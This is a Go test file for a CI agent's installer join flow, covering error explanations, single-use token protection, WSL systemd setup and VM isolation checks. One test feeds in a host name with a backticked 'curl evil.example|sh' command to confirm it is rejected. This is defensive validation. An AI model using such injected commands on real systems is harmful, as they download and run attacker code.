package installer

import (
	"bytes"
	"context"
	"crypto/x509"
	"encoding/json"
	"errors"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/eyupio/zoomies/internal/agent"
	"github.com/eyupio/zoomies/internal/backend"
	"github.com/eyupio/zoomies/internal/config"
	"github.com/eyupio/zoomies/internal/store"
)

func TestExplainJoinErrorNamesTheRemedy(t *testing.T) {
	opts := JoinOptions{ControllerURL: "https://zoomies.example.com"}

	cases := []struct {
		name string
		err  error
		want []string
	}{
		{
			name: "a token that is expired or already used",
			err:  fmt.Errorf("joining: %w", agent.ErrUnauthorized),
			want: []string{"expired", "already been used", "join-token create"},
		},
		{
			name: "a 401 from the transport",
			err:  &agent.HTTPError{Status: http.StatusUnauthorized, Method: "POST", Path: "/api/v1/agent/join"},
			want: []string{"expired", "join-token create"},
		},
		{
			name: "a host the controller has forgotten",
			err:  fmt.Errorf("joining: %w", agent.ErrHostGone),
			want: []string{"fresh join token"},
		},
		{
			name: "a certificate nothing here trusts",
			err:  &url.Error{Op: "Post", URL: "https://zoomies.example.com", Err: x509.UnknownAuthorityError{}},
			want: []string{"--ca-file", "impersonate"},
		},
		{
			name: "a certificate for another name",
			err:  &url.Error{Op: "Post", URL: "https://zoomies.example.com", Err: x509.HostnameError{Host: "other.example.com"}},
			want: []string{"other.example.com", "certificate"},
		},
		{
			name: "a name that does not resolve",
			err:  &net.DNSError{Name: "zoomies.example.com", Err: "no such host", IsNotFound: true},
			want: []string{"does not resolve"},
		},
		{
			name: "a controller nothing can reach",
			err:  &net.OpError{Op: "dial", Net: "tcp", Err: errors.New("connection refused")},
			want: []string{"could not reach", "outbound", "firewall"},
		},
		{
			name: "an endpoint that is not a controller",
			err:  &agent.HTTPError{Status: http.StatusNotFound, Method: "POST", Path: "/api/v1/agent/join"},
			want: []string{"no join endpoint", "reverse proxy"},
		},
		{
			name: "a controller that never answered",
			err:  &url.Error{Op: "Post", URL: "https://zoomies.example.com", Err: context.DeadlineExceeded},
			want: []string{"did not answer in time"},
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := explainJoinError(tc.err, opts)
			if got == nil {
				t.Fatal("want an explained error")
			}
			for _, want := range tc.want {
				if !strings.Contains(got.Error(), want) {
					t.Errorf("the message should mention %q:\n%v", want, got)
				}
			}
			if !errors.Is(got, tc.err) && !strings.Contains(got.Error(), tc.err.Error()) {
				t.Errorf("the original failure must survive for the logs:\n%v", got)
			}
		})
	}
}

func TestExplainJoinErrorPassesThroughWhatItCannotImprove(t *testing.T) {
	want := errors.New("something nobody predicted")
	if got := explainJoinError(want, JoinOptions{}); !errors.Is(got, want) {
		t.Fatalf("an unrecognised error must reach the operator unchanged, got %v", got)
	}
	if explainJoinError(nil, JoinOptions{}) != nil {
		t.Fatal("no error means no error")
	}
}

func TestJoinNeedsAControllerAndAToken(t *testing.T) {
	ctx := context.Background()
	base := JoinOptions{
		ConfigDir: t.TempDir(),
		StateDir:  t.TempDir(),
		Out:       &strings.Builder{},
		detection: &Detection{OS: "linux", Arch: "amd64", Hostname: "build-01"},
	}

	err := Join(ctx, base)
	if err == nil || !strings.Contains(err.Error(), "no controller URL") {
		t.Fatalf("want a message naming the missing controller, got: %v", err)
	}

	withURL := base
	withURL.ControllerURL = "https://zoomies.example.com"
	err = Join(ctx, withURL)
	if err == nil || !strings.Contains(err.Error(), "join token") {
		t.Fatalf("want a message naming the missing token and how to mint one, got: %v", err)
	}
	if !strings.Contains(err.Error(), "join-token create") {
		t.Fatalf("the error should say how to get a token: %v", err)
	}
}

// The join token is single-use, so a join that spends it and then fails at
// the unit file -- /etc/systemd/system needs root -- leaves the operator with a
// dead token, credentials in their home directory and an offline host on the
// controller. The refusal has to come before the controller is contacted.
func TestJoinRefusesASystemdUnitItCannotWriteBeforeSpendingTheToken(t *testing.T) {
	cases := []struct {
		name      string
		detection Detection
		service   ServiceKind
		refused   bool
	}{
		{
			name:      "a user without root on a systemd host",
			detection: Detection{OS: "linux", Arch: "amd64", Hostname: "build-01", HasSystemd: true},
			refused:   true,
		},
		{
			name:      "a unit asked for outright on a host that would not have chosen one",
			detection: Detection{OS: "linux", Arch: "amd64", Hostname: "build-01"},
			service:   ServiceSystemd,
			refused:   true,
		},
		{
			// --no-service is the escape hatch: the operator has said they will
			// run the agent themselves, so nothing needs root.
			name:      "a user without root who asks for no service",
			detection: Detection{OS: "linux", Arch: "amd64", Hostname: "build-01", HasSystemd: true},
			service:   ServiceNone,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var contacted atomic.Int32
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				contacted.Add(1)
				http.Error(w, "no", http.StatusUnauthorized)
			}))
			t.Cleanup(srv.Close)

			stateDir := t.TempDir()
			det := tc.detection
			err := Join(context.Background(), JoinOptions{
				ControllerURL:     srv.URL,
				JoinToken:         "zoojoin_test",
				ConfigDir:         t.TempDir(),
				StateDir:          stateDir,
				Service:           tc.service,
				AllowInsecureHTTP: true,
				Out:               &strings.Builder{},
				detection:         &det,
			})
			if err == nil {
				t.Fatal("the join has no controller that accepts it, so it must fail somewhere")
			}
			if !tc.refused {
				if contacted.Load() == 0 {
					t.Fatalf("a join that needs no root should reach the controller, got: %v", err)
				}
				return
			}
			for _, want := range []string{"root", "sudo", "--no-service"} {
				if !strings.Contains(err.Error(), want) {
					t.Errorf("the refusal should mention %q:\n%v", want, err)
				}
			}
			if n := contacted.Load(); n != 0 {
				t.Errorf("the controller was contacted %d times; that spends the single-use join token", n)
			}
			if _, statErr := os.Stat(filepath.Join(stateDir, "work")); statErr == nil {
				t.Error("nothing should be written before the refusal")
			}
		})
	}
}

func TestBuildRegistryRefusesAHostWithNoBackend(t *testing.T) {
	ctx := context.Background()
	det := Detection{OS: "linux", Arch: "amd64"} // nothing detected

	// An empty work directory would also stop the process backend from being
	// built, which is the "nothing at all" case an agent must refuse.
	_, _, err := buildRegistry(ctx, det, JoinOptions{}, "")
	if err == nil {
		t.Fatal("an agent with no usable backend must be refused at join time")
	}
	if !strings.Contains(err.Error(), "no usable backend") {
		t.Fatalf("the error should say what is wrong, got: %v", err)
	}
}

func TestBuildRegistryFallsBackToTheProcessBackend(t *testing.T) {
	ctx := context.Background()
	det := Detection{OS: "linux", Arch: "amd64"}

	registry, kind, err := buildRegistry(ctx, det, JoinOptions{}, t.TempDir())
	if err != nil {
		t.Fatalf("buildRegistry: %v", err)
	}
	if kind != "process" {
		t.Fatalf("with no container runtime the only choice is the process backend, got %q", kind)
	}
	if _, err := registry.Get(kind); err != nil {
		t.Fatalf("the chosen backend must be in the registry: %v", err)
	}
}

func TestBuildRegistryRefusesABackendThatIsNotThere(t *testing.T) {
	ctx := context.Background()
	_, _, err := buildRegistry(ctx, Detection{}, JoinOptions{Backend: "docker"}, t.TempDir())
	if err == nil {
		t.Skip("this host has a working Docker socket, so there is nothing to refuse")
	}
	if !strings.Contains(err.Error(), "docker") {
		t.Fatalf("the error should name the backend that was asked for, got: %v", err)
	}
}

func TestConfirmRejoinRefusesToReplaceCredentialsUnasked(t *testing.T) {
	workDir := t.TempDir()
	creds := agent.Credentials{HostID: "host_abc", AgentToken: "zooagt_secret", Controller: "https://zoomies.example.com"}
	if err := agent.Save(agent.StatePath(workDir), creds); err != nil {
		t.Fatalf("Save: %v", err)
	}

	var out strings.Builder
	opts := JoinOptions{NonInteractive: true, Out: &out, In: strings.NewReader("")}
	err := confirmRejoin(opts, newUI(&out), workDir)
	if err == nil {
		t.Fatal("replacing an existing identity must be asked for")
	}
	if !strings.Contains(err.Error(), "--yes") {
		t.Fatalf("the error should say how to proceed, got: %v", err)
	}
	if strings.Contains(out.String(), "zooagt_secret") {
		t.Fatal("the agent token must never be printed")
	}

	opts.AssumeYes = true
	if err := confirmRejoin(opts, newUI(&out), workDir); err != nil {
		t.Fatalf("--yes should proceed: %v", err)
	}
}

func TestConfirmRejoinIsQuietOnAFreshHost(t *testing.T) {
	var out strings.Builder
	opts := JoinOptions{NonInteractive: true, Out: &out, In: strings.NewReader("")}
	if err := confirmRejoin(opts, newUI(&out), t.TempDir()); err != nil {
		t.Fatalf("a host that has never joined has nothing to confirm: %v", err)
	}
	if out.String() != "" {
		t.Fatalf("nothing should have been printed:\n%s", out.String())
	}
}

// The last screen of a join has to say what this host became.
//
// It used to say the host name, the log command and "it should be on the Hosts
// page within a heartbeat" -- nothing about which build the agent is, which
// build the controller is, or what the machine measured. All three are answered
// by running the install again with different arguments, and none was visible
// until somebody opened the Hosts page and read a badge, which is how a host
// sat on 0.2-beta reporting no size at all for as long as nobody looked.
func TestReportedSizeSaysWhatTheAgentMeasuredOrThatItCouldNot(t *testing.T) {
	for _, tc := range []struct {
		name string
		in   agent.Reported
		want []string
		not  []string
	}{
		{
			name: "a machine it measured",
			in:   agent.Reported{CPUs: 12, MemoryMB: 31 * 1024, DiskTotalMB: 108 * 1024, DiskFreeMB: 15 * 1024},
			want: []string{"12 vCPU", "31 GB", "15 GB free of 108"},
		},
		{
			// An agent from before the machine package existed sends nothing,
			// and an empty field would read as "nothing to say" when what it
			// means is "this host cannot say".
			name: "an agent too old to measure",
			in:   agent.Reported{},
			want: []string{"not reported"},
			not:  []string{"0 vCPU"},
		},
		{
			// A host that runs each job in a VM of its own leaves its cores
			// and memory out, so the controller cannot size it past its VM
			// limit, and reports its disk alone.
			name: "a VM host, which reports only its disk",
			in:   agent.Reported{DiskTotalMB: 743 * 1024, DiskFreeMB: 98 * 1024},
			want: []string{"98 GB free of 743"},
			not:  []string{"0 vCPU", "not reported"},
		},
		{
			name: "cpus but no disk",
			in:   agent.Reported{CPUs: 4, MemoryMB: 8 * 1024},
			want: []string{"4 vCPU", "8 GB"},
			not:  []string{"free of"},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := reportedSize(tc.in)
			for _, w := range tc.want {
				if !strings.Contains(got, w) {
					t.Errorf("reportedSize(%+v) = %q, want it to carry %q", tc.in, got, w)
				}
			}
			for _, n := range tc.not {
				if strings.Contains(got, n) {
					t.Errorf("reportedSize(%+v) = %q, should not carry %q", tc.in, got, n)
				}
			}
		})
	}
}

// A name the controller would refuse is found out here, before the controller
// is contacted. Left to the controller the join is still refused and the token
// still unspent, but the answer arrives as a 422 the agent reads as a rejected
// join token, and the operator is told to mint another for a token that was
// never the trouble.
func TestJoinRefusesAHostNameTheControllerWouldRefuseBeforeContactingIt(t *testing.T) {
	for name, host := range map[string]string{
		"backticks around a command": "a`curl evil.example|sh`b",
		"a line break":               "two\nlines",
		"a paragraph":                strings.Repeat("a", 129),
	} {
		t.Run(name, func(t *testing.T) {
			var contacted atomic.Int32
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				contacted.Add(1)
				http.Error(w, "no", http.StatusUnauthorized)
			}))
			t.Cleanup(srv.Close)

			stateDir := t.TempDir()
			err := Join(context.Background(), JoinOptions{
				ControllerURL:     srv.URL,
				JoinToken:         "zoojoin_test",
				Name:              host,
				ConfigDir:         t.TempDir(),
				StateDir:          stateDir,
				Service:           ServiceNone,
				AllowInsecureHTTP: true,
				Out:               &strings.Builder{},
				detection:         &Detection{OS: "linux", Arch: "amd64", Hostname: "build-01"},
			})
			if err == nil {
				t.Fatalf("a join as %q went ahead", host)
			}
			for _, want := range []string{"--name", "nothing has been redeemed"} {
				if !strings.Contains(err.Error(), want) {
					t.Errorf("the refusal should mention %q:\n%v", want, err)
				}
			}
			if strings.Contains(err.Error(), "evil.example") {
				t.Errorf("the refusal repeats the name it refuses: %v", err)
			}
			if n := contacted.Load(); n != 0 {
				t.Errorf("the controller was contacted %d times; that spends the single-use join token", n)
			}
			if _, statErr := os.Stat(filepath.Join(stateDir, "work")); statErr == nil {
				t.Error("nothing should be written before the refusal")
			}
		})
	}
}

// A WSL distro is where an operator most often starts the agent by hand and
// loses it with the terminal, so the kernel strings both WSL generations report
// have to be recognised, and an ordinary Linux kernel must not be.
func TestOSReleaseIsWSLRecognisesBothGenerationsOfWSL(t *testing.T) {
	for release, want := range map[string]bool{
		"5.15.153.1-microsoft-standard-WSL2\n": true,
		"4.4.0-19041-Microsoft\n":              true,
		"6.8.0-45-generic\n":                   false,
		"":                                     false,
	} {
		if got := osReleaseIsWSL(release); got != want {
			t.Errorf("osReleaseIsWSL(%q) = %v, want %v", release, got, want)
		}
	}
}

func TestWSLServiceNotesNameTheOptionalSystemdSetting(t *testing.T) {
	joined := strings.Join(wslServiceNotes(), "\n")
	for _, want := range []string{"optionally", "/etc/wsl.conf", "systemd=true", "wsl --shutdown"} {
		if !strings.Contains(joined, want) {
			t.Errorf("the WSL notes do not mention %q:\n%s", want, joined)
		}
	}
}

func wslUpgradeOptions(t *testing.T) (UpgradeOptions, *bytes.Buffer, string) {
	t.Helper()
	dir := t.TempDir()
	var out bytes.Buffer
	conf := filepath.Join(dir, "wsl.conf")
	return UpgradeOptions{
		ConfigDir:  dir,
		BinaryPath: "/usr/local/bin/zoomies",
		Mode:       ModeAgent,
		Out:        &out,
		isWSL:      func() bool { return true },
		hasSystemd: func() bool { return false },
		wslConf:    conf,
		run: func(context.Context, string, ...string) (string, error) {
			return "", errors.New("System has not been booted with systemd")
		},
	}, &out, conf
}

// On a WSL distro without systemd the agent is a process somebody started, so
// the upgrade has no unit to find. It used to say only that no deployment
// existed, which sent an operator looking for an install that was fine.
func TestUpgradeOffersToTurnSystemdOnInAWSLDistroWithoutIt(t *testing.T) {
	opts, out, conf := wslUpgradeOptions(t)
	if err := os.WriteFile(conf, []byte("[automount]\nenabled=true\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	opts.AssumeYes = true
	err := Upgrade(context.Background(), opts)
	if err == nil || !strings.Contains(err.Error(), "wsl --shutdown") {
		t.Fatalf("err = %v, want the instruction to restart the distro", err)
	}
	got, _ := os.ReadFile(conf)
	if want := "[automount]\nenabled=true\n\n[boot]\nsystemd=true\n"; string(got) != want {
		t.Fatalf("wsl.conf = %q, want %q", got, want)
	}
	if _, err := os.Stat(conf + ".zoomies-bak"); err != nil {
		t.Fatalf("the original wsl.conf was not kept: %v", err)
	}
	if !strings.Contains(out.String(), "WSL") {
		t.Fatalf("output = %q, does not say this is WSL", out.String())
	}
}

func TestUpgradeLeavesWSLConfAloneWithoutApprovalOrUnderCheck(t *testing.T) {
	for name, tweak := range map[string]func(*UpgradeOptions){
		"no approval": func(o *UpgradeOptions) {},
		"check":       func(o *UpgradeOptions) { o.Check = true; o.AssumeYes = true },
		"declined": func(o *UpgradeOptions) {
			o.Interactive = true
			o.In = strings.NewReader("n\n")
		},
	} {
		t.Run(name, func(t *testing.T) {
			opts, _, conf := wslUpgradeOptions(t)
			tweak(&opts)
			if err := Upgrade(context.Background(), opts); err == nil {
				t.Fatal("an upgrade with no service reported success")
			}
			if _, err := os.Stat(conf); err == nil {
				t.Fatal("wsl.conf was written without approval")
			}
		})
	}
}

func TestUpgradeSaysTheDistroNeedsRestartingWhenWSLConfAlreadyTurnsSystemdOn(t *testing.T) {
	opts, _, conf := wslUpgradeOptions(t)
	if err := os.WriteFile(conf, []byte("[boot]\nsystemd=true\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	opts.AssumeYes = true
	err := Upgrade(context.Background(), opts)
	if err == nil || !strings.Contains(err.Error(), "already turns systemd on") {
		t.Fatalf("err = %v, want it to say only a restart is missing", err)
	}
}

func TestWithWSLSystemdKeepsTheRestOfTheFile(t *testing.T) {
	for in, want := range map[string]string{
		"":                                     "[boot]\nsystemd=true\n",
		"[boot]\ncommand=service x start\n":    "[boot]\nsystemd=true\ncommand=service x start\n",
		"[boot]\nsystemd=false\n[user]\na=b\n": "[boot]\nsystemd=true\n[user]\na=b\n",
		"[user]\ndefault=me\n":                 "[user]\ndefault=me\n\n[boot]\nsystemd=true\n",
	} {
		if got := withWSLSystemd(in); got != want {
			t.Errorf("withWSLSystemd(%q) = %q, want %q", in, got, want)
		}
	}
}

// vmpalStubBackend answers the two questions a join asks of the VM backend. The
// real one reports itself available only on a Mac with a working policy check.
type vmpalStubBackend struct {
	backend.Backend
	info backend.Info
}

func (b vmpalStubBackend) Kind() store.BackendKind            { return store.BackendProcess }
func (b vmpalStubBackend) Probe(context.Context) backend.Info { return b.info }

func vmpalStub(info backend.Info) func(backend.VMPalOptions) (*backend.Registry, error) {
	info.Kind = store.BackendProcess
	info.Endpoint = "stub-vmpal"
	return func(backend.VMPalOptions) (*backend.Registry, error) {
		return backend.NewRegistry(vmpalStubBackend{info: info}), nil
	}
}

const vmpalJoinFile = `agent:
  vmpal:
    template: example-macos-template
    max_vms: 2
    guest_cidr: 192.0.2.0/24
    policy_check: /usr/local/libexec/example-policy-check
    egress_must_allow: ["github.com:443"]
    egress_must_block: ["198.51.100.10:443"]
`

func writeVMPalJoinFile(t *testing.T, body string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "vmpal.yaml")
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

// joinController is a controller that accepts a join and records what it was told.
type joinController struct {
	*httptest.Server
	contacted atomic.Int32
	joined    agent.JoinRequest
	beat      agent.HeartbeatRequest
}

func newJoinController(t *testing.T) *joinController {
	t.Helper()
	c := &joinController{}
	c.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		c.contacted.Add(1)
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case agent.PathJoin:
			_ = json.NewDecoder(r.Body).Decode(&c.joined)
			_ = json.NewEncoder(w).Encode(agent.JoinResponse{HostID: "host-1", AgentToken: "zooagent_test", HeartbeatInterval: "30s"})
		case agent.PathHeartbeat:
			_ = json.NewDecoder(r.Body).Decode(&c.beat)
			_ = json.NewEncoder(w).Encode(agent.HeartbeatResponse{OK: true})
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(c.Close)
	return c
}

func vmpalJoinOptions(t *testing.T, url string) JoinOptions {
	t.Helper()
	return JoinOptions{
		ControllerURL:     url,
		JoinToken:         "zoojoin_test",
		ConfigDir:         t.TempDir(),
		StateDir:          t.TempDir(),
		Service:           ServiceNone,
		AllowInsecureHTTP: true,
		NonInteractive:    true,
		ProcessIsolation:  config.ProcessIsolationVMPal,
		VMPalConfigFile:   writeVMPalJoinFile(t, vmpalJoinFile),
		vmpalRegistry:     vmpalStub(backend.Info{Available: true}),
		Out:               &strings.Builder{},
		detection:         &Detection{OS: "darwin", Arch: "arm64", Hostname: "mac-01", User: "ada"},
	}
}

// Every row here is refused with the token unspent: it is single use, and a host
// refused after redeeming it is an offline record somebody has to clean up.
func TestAJoinRefusesWhatCannotIsolateJobsBeforeSpendingTheToken(t *testing.T) {
	const otherFailure = "the template is running; shut it down"
	cases := []struct {
		name   string
		change func(*testing.T, *JoinOptions)
		want   string
		// probed is a refusal that needs the backend, so the work directory exists.
		probed bool
	}{
		{name: "a Mac that was not asked", want: "--process-isolation", change: func(_ *testing.T, o *JoinOptions) {
			o.ProcessIsolation, o.VMPalConfigFile = "", ""
		}},
		{name: "a mode that does not exist", want: "not a mode", change: func(_ *testing.T, o *JoinOptions) { o.ProcessIsolation = "VMPal" }},
		{name: "vmpal with no file", want: "--vmpal-config", change: func(_ *testing.T, o *JoinOptions) { o.VMPalConfigFile = "" }},
		{name: "none with a file", want: "--vmpal-config", change: func(_ *testing.T, o *JoinOptions) { o.ProcessIsolation = config.ProcessIsolationNone }},
		{name: "a file with no mode", want: "--process-isolation", change: func(_ *testing.T, o *JoinOptions) { o.ProcessIsolation = "" }},
		{name: "vmpal as root", want: "root", change: func(_ *testing.T, o *JoinOptions) {
			det := *o.detection
			det.Root = true
			o.detection = &det
		}},
		{name: "vmpal with the docker backend", want: "--backend", change: func(_ *testing.T, o *JoinOptions) { o.Backend = store.BackendDocker }},
		{name: "vmpal with the podman backend", want: "--backend", change: func(_ *testing.T, o *JoinOptions) { o.Backend = store.BackendPodman }},
		{name: "vmpal with a Docker socket", want: "--docker-host", change: func(_ *testing.T, o *JoinOptions) { o.DockerHost = "unix:///var/run/docker.sock" }},
		{name: "a capacity that is not max_vms", want: "--capacity", change: func(_ *testing.T, o *JoinOptions) { o.Capacity = 1 }},
		{name: "a negative capacity", want: "--capacity", change: func(_ *testing.T, o *JoinOptions) { o.Capacity = -1 }},
		{name: "a file with a misspelt key", want: "templte", change: func(t *testing.T, o *JoinOptions) {
			o.VMPalConfigFile = writeVMPalJoinFile(t, "agent:\n  vmpal:\n    templte: example\n")
		}},
		{name: "a file missing a required value", want: "agent.vmpal.template", change: func(t *testing.T, o *JoinOptions) {
			o.VMPalConfigFile = writeVMPalJoinFile(t, strings.Replace(vmpalJoinFile, "    template: example-macos-template\n", "", 1))
		}},
		{name: "a file that is not there", want: "VMPal settings", change: func(t *testing.T, o *JoinOptions) {
			o.VMPalConfigFile = filepath.Join(t.TempDir(), "missing.yaml")
		}},
		{name: "a probe that fails for any other reason", want: otherFailure, probed: true, change: func(_ *testing.T, o *JoinOptions) {
			o.vmpalRegistry = vmpalStub(backend.Info{Detail: otherFailure})
		}},
		{name: "a probe that says nothing", want: "not usable", probed: true, change: func(_ *testing.T, o *JoinOptions) {
			o.vmpalRegistry = vmpalStub(backend.Info{})
		}},
		// The real backend, which this commit gives a gate that refuses every
		// clone: its Probe is unavailable, so the join must not go ahead.
		{name: "the real backend with no policy gate", want: "not usable", probed: true, change: func(_ *testing.T, o *JoinOptions) {
			o.vmpalRegistry = nil
		}},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if tc.name == "the real backend with no policy gate" && runtime.GOOS == "windows" {
				t.Skip("the real backend's vmpal path is a macOS one, which is not absolute on Windows, so it is refused before it is probed")
			}
			ctrl := newJoinController(t)
			opts := vmpalJoinOptions(t, ctrl.URL)
			tc.change(t, &opts)

			err := Join(context.Background(), opts)
			if err == nil {
				t.Fatal("the join was allowed")
			}
			if !strings.Contains(err.Error(), tc.want) {
				t.Errorf("the refusal should mention %q:\n%v", tc.want, err)
			}
			if !strings.Contains(err.Error(), "nothing has been redeemed") {
				t.Errorf("the refusal should say the token is still good:\n%v", err)
			}
			if n := ctrl.contacted.Load(); n != 0 {
				t.Errorf("the controller was contacted %d times; that spends the single-use token", n)
			}
			if _, statErr := os.Stat(filepath.Join(opts.StateDir, "work")); !tc.probed && statErr == nil {
				t.Error("nothing should be written before a refusal of the flags")
			}
			if _, statErr := os.Stat(filepath.Join(opts.ConfigDir, "zoomies.yaml")); statErr == nil {
				t.Error("a refused join wrote a config file")
			}
		})
	}
}

func TestAVMJoinOffersOnlyTheVMBackendAndWritesWhatTheAgentNeeds(t *testing.T) {
	// max_vms 1, because this detection's default capacity is 2 and a figure
	// equal to the default would pass with the capacity rule gone.
	for name, capacity := range map[string]int{"capacity left out": 0, "capacity equal to max_vms": 1} {
		t.Run(name, func(t *testing.T) {
			ctrl := newJoinController(t)
			opts := vmpalJoinOptions(t, ctrl.URL)
			opts.VMPalConfigFile = writeVMPalJoinFile(t, strings.Replace(vmpalJoinFile, "max_vms: 2", "max_vms: 1", 1))
			opts.Capacity = capacity
			if err := Join(context.Background(), opts); err != nil {
				t.Fatal(err)
			}

			for what, sent := range map[string][]backend.Info{"join": ctrl.joined.Backends, "first heartbeat": ctrl.beat.Backends} {
				if len(sent) != 1 || sent[0].Kind != store.BackendProcess || sent[0].Endpoint != "stub-vmpal" {
					t.Errorf("the %s offered %+v; want the VM backend and nothing else", what, sent)
				}
			}
			if ctrl.joined.Capacity != 1 || ctrl.beat.Capacity != 1 {
				t.Errorf("capacity joined %d, heartbeat %d; want max_vms, 1", ctrl.joined.Capacity, ctrl.beat.Capacity)
			}

			cfg, err := config.Load(filepath.Join(opts.ConfigDir, "zoomies.yaml"))
			if err != nil {
				t.Fatal(err)
			}
			if cfg.Agent.ProcessIsolation != config.ProcessIsolationVMPal || cfg.Source("agent.process_isolation") != config.SourceFile {
				t.Errorf("isolation = %q from %s; want vmpal from the file", cfg.Agent.ProcessIsolation, cfg.Source("agent.process_isolation"))
			}
			if cfg.Agent.Backend != "process" || cfg.Agent.Embedded || cfg.Agent.Capacity != 1 || cfg.Agent.VMPal.MaxVMs != 1 || cfg.Agent.VMPal.Template != "example-macos-template" {
				t.Errorf("the written agent is %+v", cfg.Agent)
			}
			if err := cfg.ProcessIsolationFindings("darwin").Err(); err != nil {
				t.Errorf("the agent this join installed would refuse to start: %v", err)
			}
		})
	}
}

// VMs somebody else is running clear when they shut down, and the host is held
// back from taking work until they do. Nothing about the Mac itself is wrong.
func TestAVMJoinGoesAheadWhenOtherVMsHoldEverySlot(t *testing.T) {
	ctrl := newJoinController(t)
	opts := vmpalJoinOptions(t, ctrl.URL)
	detail := backend.VMPalSlotsOccupiedDetail + " 2 of this host's VM slots (other-vm); shut one down to free a slot"
	opts.vmpalRegistry = vmpalStub(backend.Info{Detail: detail})
	if err := Join(context.Background(), opts); err != nil {
		t.Fatal(err)
	}
	if len(ctrl.joined.Backends) != 1 || ctrl.joined.Backends[0].Available {
		t.Errorf("the join offered %+v; want the VM backend, reported as unavailable", ctrl.joined.Backends)
	}
}

func TestAJoinWithoutVMsWritesTheChoiceItWasGiven(t *testing.T) {
	cases := []struct {
		name, os, mode string
		wantSource     config.Source
	}{
		// Written, because a Mac's next start refuses a file without it.
		{"none on a Mac", "darwin", config.ProcessIsolationNone, config.SourceFile},
		{"none on Linux", "linux", config.ProcessIsolationNone, config.SourceFile},
		// An ordinary Linux join is not asked and its file does not change.
		{"nothing said on Linux", "linux", "", config.SourceDefault},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			ctrl := newJoinController(t)
			opts := vmpalJoinOptions(t, ctrl.URL)
			opts.ProcessIsolation, opts.VMPalConfigFile, opts.vmpalRegistry = tc.mode, "", nil
			opts.Backend = store.BackendProcess
			opts.detection = &Detection{OS: tc.os, Arch: "arm64", Hostname: "host-01", User: "ada"}
			if err := Join(context.Background(), opts); err != nil {
				t.Fatal(err)
			}
			cfg, err := config.Load(filepath.Join(opts.ConfigDir, "zoomies.yaml"))
			if err != nil {
				t.Fatal(err)
			}
			if cfg.Agent.ProcessIsolation != tc.mode || cfg.Source("agent.process_isolation") != tc.wantSource {
				t.Errorf("isolation = %q from %s; want %q from %s", cfg.Agent.ProcessIsolation, cfg.Source("agent.process_isolation"), tc.mode, tc.wantSource)
			}
		})
	}
}
